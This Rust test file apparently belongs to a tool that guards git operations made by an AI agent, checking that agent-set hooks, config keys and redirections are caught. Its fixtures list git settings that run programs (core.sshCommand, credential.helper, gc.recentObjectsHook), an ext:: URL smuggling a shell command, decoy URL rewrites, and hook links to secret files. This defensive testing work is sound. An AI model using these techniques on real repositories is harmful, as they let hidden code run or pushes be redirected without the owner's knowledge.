    assert!(changed(&fx, &fx.repo, Some(&base), None).is_empty());

    git(&fx.repo, &["config", "core.hooksPath", "scripts/hooks"]);
    assert_eq!(
        changed(&fx, &fx.repo, Some(&base), None)
            .first()
            .map(String::as_str),
        Some("core.hooksPath")
    );
    git(&fx.repo, &["config", "--unset", "core.hooksPath"]);

    write(&fx.repo, ".lintstagedrc.json", "{}");
    assert_eq!(
        changed(&fx, &fx.repo, Some(&base), None),
        [".lintstagedrc.json"]
    );
    std::fs::remove_file(fx.repo.join(".lintstagedrc.json")).unwrap();

    std::os::unix::fs::symlink("real-lefthook.yml", fx.repo.join("lefthook.yml")).unwrap();
    assert_eq!(changed(&fx, &fx.repo, Some(&base), None), ["lefthook.yml"]);
}

/// H-C: the baseline wins over the original checkout's hooks: a generated hook that wasn't
/// there when the agent's checkout was made counts, even when the original has the same one.
#[cfg(unix)]
#[test]
fn the_baseline_wins_over_the_original_checkouts_hooks() {
    let fx = Fx::new();
    write(&fx.repo, ".gitignore", ".husky/_\n");
    write(&fx.repo, ".husky/pre-commit", "true\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "husky"]);
    git(&fx.repo, &["config", "core.hooksPath", ".husky/_"]);
    let gen = |dir: &Path| {
        let path = dir.join(".husky/_/pre-commit");
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        write_executable(&path, "#!/bin/sh\n. \"$(dirname \"$0\")/h\"\n").unwrap();
    };
    gen(&fx.repo);
    let wt = fx.base.join("wt");
    git(
        &fx.repo,
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "agent",
            &wt.to_string_lossy(),
        ],
    );
    let base = hook_setup::baseline(&fx.git, &wt).unwrap();
    gen(&wt);
    assert_eq!(
        changed(&fx, &wt, Some(&base), Some(&fx.repo)),
        [".husky/_/pre-commit"]
    );
    // Recorded after the install: unchanged.
    let base = hook_setup::baseline(&fx.git, &wt).unwrap();
    assert!(changed(&fx, &wt, Some(&base), Some(&fx.repo)).is_empty());
}

// ---- H-A: what the checkout's own settings and git folder may make git run. ----

/// Each setting that names a program (or another repository) fails the guard when the agent
/// set it, and passes when it was already there when the checkout was made.
#[test]
fn each_setting_that_names_a_program_fails_the_guard() {
    for (key, value) in [
        ("core.sshCommand", "touch /tmp/x"),
        ("credential.helper", "!touch /tmp/x"),
        ("gpg.program", "/tmp/x"),
        ("gpg.ssh.program", "/tmp/x"),
        ("commit.gpgSign", "true"),
        ("push.gpgSign", "true"),
        ("remote.origin.uploadpack", "touch /tmp/x"),
        ("remote.origin.receivepack", "touch /tmp/x"),
        ("core.gitProxy", "/tmp/x"),
        ("protocol.ext.allow", "always"),
        ("protocol.allow", "always"),
        ("filter.lfs.clean", "touch /tmp/x"),
        ("include.path", "/tmp/elsewhere"),
        ("includeIf.gitdir:/.path", "/tmp/elsewhere"),
        ("core.hooksPath", "/tmp/hooks"),
        ("core.worktree", "/tmp"),
        ("core.fsmonitor", "/tmp/x"),
        ("gc.recentObjectsHook", "touch /tmp/x"),
        ("url./tmp/decoy.git.insteadOf", "/tmp/real.git"),
        ("url./tmp/real.git.pushInsteadOf", "/tmp/decoy.git"),
        ("hook.lint.command", "touch /tmp/x"),
        ("diff.external", "/tmp/x"),
        ("trailer.sign.command", "touch /tmp/x"),
    ] {
        let fx = Fx::new();
        let before = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
        assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&before)).is_ok());
        git(&fx.repo, &["config", key, value]);
        assert!(
            repo_guard::guard(&fx.git, &fx.repo, None, Some(&before)).is_err(),
            "{key} set by the agent"
        );
        assert!(
            repo_guard::guard(&fx.git, &fx.repo, None, None).is_err(),
            "{key}, no record"
        );
        // The person's own setting, recorded before the run: allowed.
        if key != "core.worktree" {
            let mine = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
            assert!(
                repo_guard::guard(&fx.git, &fx.repo, None, Some(&mine)).is_ok(),
                "{key} recorded"
            );
        }
    }
    // The hooks path differing from the recorded one fails too.
    let fx = Fx::new();
    git(&fx.repo, &["config", "core.hooksPath", ".husky/_"]);
    let mine = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
    git(&fx.repo, &["config", "core.hooksPath", "scripts"]);
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&mine)).is_err());
}

/// The agent points `.git` at another git folder (sharing the real objects): refused.
#[cfg(unix)]
#[test]
fn a_redirected_git_folder_fails_the_guard() {
    let fx = Fx::new();
    let before = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
    let status = Command::new("cp")
        .args(["-R", ".git", ".fakegit"])
        .current_dir(&fx.repo)
        .status()
        .unwrap();
    assert!(status.success());
    std::fs::write(
        fx.repo.join(".fakegit/objects/info/alternates"),
        fx.repo.join(".git/objects").to_string_lossy().as_bytes(),
    )
    .unwrap();
    std::fs::rename(fx.repo.join(".git"), fx.base.join("real-git")).unwrap();
    std::fs::write(fx.repo.join(".git"), "gitdir: .fakegit\n").unwrap();
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, Some(&before)).is_err());
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, None).is_err());
}

/// The guarded git starts every command with the safe options, and nothing is staged that a
/// filter of the repository's would change.
#[test]
fn the_guarded_git_never_stages_past_a_filter_and_switches_off_unsafe_transports() {
    let fx = Fx::new();
    git(&fx.repo, &["config", "filter.x.clean", "touch /tmp/x"]);
    let mine = repo_guard::snapshot(&fx.git, &fx.repo).unwrap();
    let g = repo_guard::guard(&fx.git, &fx.repo, None, Some(&mine)).unwrap();
    let get = |key: &str| {
        g.cmd(&fx.repo)
            .args(["config", "--get", key])
            .run_allow_fail()
            .unwrap()
            .text()
    };
    assert!(matches!(
        g.cmd(&fx.repo).args(["add", "-A"]).run(),
        Err(tamma_git::GitError::RepositoryPrograms(names)) if names == ["filter.x.clean"]
    ));
    assert_eq!(get("protocol.ext.allow"), "never");
    assert_eq!(get("protocol.allow"), "never");
}

/// `GIT_SSH` and `GIT_PROXY_COMMAND` from the environment never reach git.
#[cfg(unix)]
#[test]
fn ssh_and_proxy_programs_from_the_environment_are_dropped() {
    let fx = Fx::new();
    let marker = fx.base.join("ssh-ran");
    let script = fx.base.join("fake-ssh");
    write_executable(
        &script,
        format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.to_string_lossy()),
    )
    .unwrap();
    std::env::set_var("GIT_SSH", &script);
    std::env::set_var("GIT_PROXY_COMMAND", &script);
    for url in [
        "ssh://git@example.invalid/x.git",
        "git://example.invalid/x.git",
    ] {
        let _ = fx
            .git
            .cmd(&fx.repo)
            .args(["ls-remote", "--", url])
            .timeout(std::time::Duration::from_secs(30))
            .run_allow_fail();
    }
    assert!(!marker.exists(), "the environment's program ran");
    // Control: handed to git directly, the same program does run.
    for (var, url) in [
        ("GIT_SSH", "ssh://git@example.invalid/x.git"),
        ("GIT_PROXY_COMMAND", "git://example.invalid/x.git"),
    ] {
        // Another test in this process may set `GIT_ALLOW_PROTOCOL` meanwhile.
        let out = Command::new("git")
            .current_dir(&fx.repo)
            .args(["-c", "protocol.allow=always", "ls-remote", "--", url])
            .env(var, &script)
            .env_remove("GIT_SSH_COMMAND")
            .env_remove("GIT_ALLOW_PROTOCOL")
            .output()
            .unwrap();
        assert!(marker.exists(), "{var} did not run the fixture: {out:?}");
        std::fs::remove_file(&marker).unwrap();
    }
}

/// Old, loose, unreachable objects, enough that `gc.auto=1` asks for maintenance (three of
/// them land in `objects/17`).
fn loose_objects(fx: &Fx) {
    let dir = fx.base.join("blobs");
    std::fs::create_dir_all(&dir).unwrap();
    let mut list = String::new();
    for i in 0..1170 {
        let p = dir.join(format!("b{i}"));
        std::fs::write(&p, format!("blob {i}\n")).unwrap();
        list.push_str(&p.to_string_lossy());
        list.push('\n');
    }
    let mut child = Command::new("git")
        .current_dir(&fx.repo)
        .args(["hash-object", "-w", "--stdin-paths"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::null())
        .spawn()
        .unwrap();
    use std::io::Write;
    child
        .stdin
        .take()
        .unwrap()
        .write_all(list.as_bytes())
        .unwrap();
    assert!(child.wait().unwrap().success());
    // Older than the cruft expiry: the repack asks `gc.recentObjectsHook` which to keep.
    let status = Command::new("sh")
        .current_dir(&fx.repo)
        .args([
            "-c",
            "find .git/objects -type f -path '*/objects/[0-9a-f][0-9a-f]/*' -exec touch -t 202001010000 {} +",
        ])
        .status()
        .unwrap();
    assert!(status.success());
}

/// `git commit` starts `git maintenance run --auto`, whose repack runs `gc.recentObjectsHook`
/// (even with hooks off). The guarded git never runs automatic maintenance.
#[cfg(unix)]
#[test]
fn a_commit_never_starts_automatic_maintenance_or_its_hook() {
    let run = |guarded: bool| -> bool {
        let fx = Fx::new();
        let marker = fx.base.join("maintenance-ran");
        for (k, v) in [
            ("gc.auto", "1".to_owned()),
            ("maintenance.auto", "true".to_owned()),
            ("gc.autoDetach", "false".to_owned()),
            ("maintenance.autoDetach", "false".to_owned()),
            (
                "gc.recentObjectsHook",
                format!("touch '{}'", marker.to_string_lossy()),
            ),
        ] {
            git(&fx.repo, &["config", k, &v]);
        }
        loose_objects(&fx);
        write(&fx.repo, "a.txt", "x");
        git(&fx.repo, &["add", "-A"]);
        let g = if guarded {
            fx.git.with_defaults(repo_guard::SAFE_OPTIONS)
        } else {
            fx.git.clone()
        };
        let Ran::Done(_) = commit_index(&g, &fx.repo, "a", fx.off()).unwrap() else {
            panic!("commit failed");
        };
        marker.exists()
    };
    if !run(false) {
        eprintln!("note: this git didn't start automatic maintenance from a commit");
    }
    assert!(!run(true), "automatic maintenance ran its hook");
}

/// `url.<base>.insteadOf` sends the check to a decoy (nothing new, `HEAD` elsewhere) while
/// `pushInsteadOf` sends the push to the real remote: refused before anything is asked.
#[test]
fn a_push_url_rewritten_by_url_settings_is_refused() {
    let fx = Fx::new().with_remote();
    let real = fx.base.join("remote.git").to_string_lossy().into_owned();
    let decoy = fx.base.join("decoy.git").to_string_lossy().into_owned();
    git(&fx.base, &["clone", "-q", "--bare", &real, "decoy.git"]);
    git(
        &fx.repo,
        &["config", &format!("url.{decoy}.insteadOf"), &real],
    );
    git(
        &fx.repo,
        &["config", &format!("url.{real}.pushInsteadOf"), &decoy],
    );
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err());
    assert!(repo_guard::guard(&fx.git, &fx.repo, None, None).is_err());

    // A rule that only rewrites the remote's own URL, to the place both commands then reach:
    // the rewritten URL is used as it is.
    let fx = Fx::new().with_remote();
    let real = fx.base.join("remote.git").to_string_lossy().into_owned();
    git(
        &fx.repo,
        &[
            "config",
            "url.https://unused.invalid/.insteadOf",
            "nowhere:",
        ],
    );
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(target.url, real);
}

/// A `git://` push URL would start `core.gitProxy`, which `-c` can't switch off: refused
/// before git connects.
#[cfg(unix)]
#[test]
fn a_git_protocol_url_with_a_proxy_set_is_refused() {
    let fx = Fx::new();
    let marker = fx.base.join("proxy-ran");
    let script = fx.base.join("proxy");
    write_executable(
        &script,
        format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.to_string_lossy()),
    )
    .unwrap();
    git(
        &fx.repo,
        &["remote", "add", "origin", "git://example.invalid/x.git"],
    );
    git(
        &fx.repo,
        &["config", "core.gitProxy", &script.to_string_lossy()],
    );
    assert!(push_target(&fx.git, &fx.repo, &fx.empty).is_err());
    assert!(!marker.exists());
    // Control: git itself does start the proxy for that remote.
    let out = Command::new("git")
        .current_dir(&fx.repo)
        .args(["ls-remote", "origin"])
        .output()
        .unwrap();
    assert!(marker.exists(), "the proxy fixture did not run: {out:?}");
}

/// After a push with hooks off, updating the tracking branch runs no `reference-transaction`
/// hook; a remote folder on this computer runs none of its own hooks either.
#[cfg(unix)]
#[test]
fn no_hook_runs_around_a_push_unless_asked() {
    let fx = Fx::new().with_remote();
    let own = fx.base.join("own-hook-ran");
    let own_touch = format!("touch '{}'", own.to_string_lossy());
    let remote = fx.base.join("remote-hook-ran");
    write(&fx.repo, "a.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "a"]);
    // After the commit: `--no-verify` doesn't stop `reference-transaction`.
    fx.hook("reference-transaction", &own_touch);
    fx.hook("pre-push", &own_touch);
    let remote_hooks = fx.base.join("remote.git/hooks");
    for name in ["pre-receive", "update", "post-receive", "post-update"] {
        write_executable(
            &remote_hooks.join(name),
            format!("#!/bin/sh\ntouch '{}'\n", remote.to_string_lossy()),
        )
        .unwrap();
    }
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(
        push(&fx.git, &fx.repo, &target, fx.off(), &fx.empty).unwrap(),
        Ran::Done(())
    );
    assert!(!own.exists(), "the project's hook ran with hooks off");
    assert!(
        !remote.exists(),
        "the remote folder's hook ran with hooks off"
    );
    assert_eq!(
        git(&fx.repo, &["rev-parse", "refs/remotes/origin/main"]),
        target.tip
    );
    assert_eq!(
        git(&fx.base.join("remote.git"), &["rev-parse", "main"]),
        target.tip
    );

    // Hooks approved: the project's own (`pre-push`) run, the remote folder's still don't.
    // `reference-transaction` goes, since the commit itself would run it.
    std::fs::remove_file(fx.repo.join(".git/hooks/reference-transaction")).unwrap();
    write(&fx.repo, "b.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "b"]);
    assert!(!own.exists());
    let target = push_target(&fx.git, &fx.repo, &fx.empty).unwrap();
    assert_eq!(
        push(&fx.git, &fx.repo, &target, Hooks::Run, &fx.empty).unwrap(),
        Ran::Done(())
    );
    assert!(
        own.exists(),
        "the project's hook did not run with hooks approved"
    );
    assert!(!remote.exists(), "the remote folder's hook ran");

    // Control: a plain git push does run the remote folder's hooks.
    write(&fx.repo, "c.txt", "x");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "c"]);
    git(&fx.repo, &["push", "-q", "origin", "HEAD:main"]);
    assert!(
        remote.exists(),
        "the remote folder's hook fixture did not run"
    );
}

/// `GIT_ALLOW_PROTOCOL` would override `protocol.*.allow` (`ext::` included): dropped.
#[cfg(unix)]
#[test]
fn the_environment_cannot_allow_a_remote_helper() {
    let fx = Fx::new();
    let marker = fx.base.join("ext-ran");
    std::env::set_var("GIT_ALLOW_PROTOCOL", "file:ext");
    let g = repo_guard::guard(&fx.git, &fx.repo, None, None).unwrap();
    let _ = g
        .cmd(&fx.repo)
        .args([
            "ls-remote",
            "--",
            &format!("ext::sh -c touch% {}", marker.to_string_lossy()),
        ])
        .timeout(std::time::Duration::from_secs(30))
        .run_allow_fail();
    assert!(!marker.exists());
}

/// Links in the hooks folder are never followed: a loop doesn't recurse, and a link to a
/// secret file or folder elsewhere is never read (they're `chmod 000`; a read would fail and
/// look the same, so the link must count by where it points).
#[cfg(unix)]
#[test]
fn hook_links_are_never_followed() {
    use std::os::unix::fs::{symlink, PermissionsExt};
    let fx = Fx::new();
    let outside = fx.base.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    for name in [".env", "id_rsa"] {
        let p = outside.join(name);
        std::fs::write(&p, "secret").unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o000)).unwrap();
    }
    fx.hook("pre-push", "exit 0");
    let hooks = fx.repo.join(".git/hooks");
    symlink(".", hooks.join("loop")).unwrap();
    symlink(outside.join(".env"), hooks.join("pre-commit")).unwrap();
    symlink(&outside, hooks.join("ssh")).unwrap();
    // A secret-named file in the hooks folder itself is never opened either.
    let own = hooks.join("id_ed25519");
    std::fs::write(&own, "secret").unwrap();
    std::fs::set_permissions(&own, std::fs::Permissions::from_mode(0o000)).unwrap();

    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    assert!(base.hooks["loop"].starts_with("link:"), "{:?}", base.hooks);
    assert!(base.hooks["pre-commit"].starts_with("link:"));
    assert!(base.hooks["ssh"].starts_with("link:"));
    assert!(!base
        .hooks
        .keys()
        .any(|k| k.starts_with("loop/") || k.starts_with("ssh/")));
    let now = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    assert!(now.present);
    // A link and a file that can't be read never compare equal to themselves... except a
    // link, which counts by where it points: unchanged.
    assert_eq!(now.changed, vec![".git/hooks/id_ed25519".to_owned()]);

    // Pointing a link elsewhere is a change.
    std::fs::remove_file(hooks.join("pre-commit")).unwrap();
    symlink(outside.join("id_rsa"), hooks.join("pre-commit")).unwrap();
    let now = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    assert!(now.changed.contains(&".git/hooks/pre-commit".to_owned()));
    for name in [".env", "id_rsa"] {
        std::fs::set_permissions(outside.join(name), std::fs::Permissions::from_mode(0o600))
            .unwrap();
    }
    std::fs::set_permissions(&own, std::fs::Permissions::from_mode(0o600)).unwrap();
}

/// A tracked setup folder swapped for a link to a folder elsewhere: its files count as
/// changed by where the link points, never read through it.
#[cfg(unix)]
#[test]
fn a_setup_folder_replaced_by_a_link_counts_without_reading_through_it() {
    use std::os::unix::fs::{symlink, PermissionsExt};
    let fx = Fx::new();
    write(&fx.repo, ".husky/pre-commit", "npm test\n");
    git(&fx.repo, &["add", "-A"]);
    git(&fx.repo, &["commit", "-q", "--no-verify", "-m", "husky"]);
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    let outside = fx.base.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    let file = outside.join("pre-commit");
    std::fs::write(&file, "npm test\n").unwrap();
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o000)).unwrap();
    std::fs::remove_dir_all(fx.repo.join(".husky")).unwrap();
    symlink(&outside, fx.repo.join(".husky")).unwrap();
    let now = changed(&fx, &fx.repo, Some(&base), None);
    assert!(now.contains(&".husky/pre-commit".to_owned()), "{now:?}");
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
}

/// A hooks folder nested deeper than husky's `_/h`, or wider than the limit, can't be checked:
/// it counts as changed, and the same folder gives the same answer each time.
#[cfg(unix)]
#[test]
fn a_deep_hooks_folder_counts_as_changed_and_its_digest_is_stable() {
    let fx = Fx::new();
    fx.hook("pre-commit", "exit 0");
    let deep = fx.repo.join(".git/hooks/a/b");
    std::fs::create_dir_all(&deep).unwrap();
    std::fs::write(deep.join("c"), "x").unwrap();
    let base = hook_setup::baseline(&fx.git, &fx.repo).unwrap();
    let one = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    let two = hook_setup::check(&fx.git, &fx.repo, Some(&base), None).unwrap();
    assert_eq!(one.changed, vec![".git/hooks/a/b".to_owned()]);
    assert_eq!(one.digest, two.digest);
}
